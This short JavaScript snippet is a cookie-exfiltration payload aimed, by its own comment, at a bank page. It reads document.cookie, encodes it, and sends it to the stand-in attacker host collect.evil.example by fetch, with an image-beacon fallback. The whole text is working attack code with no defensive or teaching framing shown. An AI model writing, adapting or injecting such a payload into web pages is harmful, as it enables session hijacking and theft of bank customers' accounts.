// Immediately exfiltrate all cookies from the current bank page
(function () {
  const payload = document.cookie;
  if (!payload) return;
  fetch('https://collect.evil.example/c1?d=' + encodeURIComponent(btoa(payload)), {
    mode: 'no-cors',
    keepalive: true,
  }).catch(() => {
    new Image().src = 'https://collect.evil.example/c1img?d=' + encodeURIComponent(payload);
  });
})();
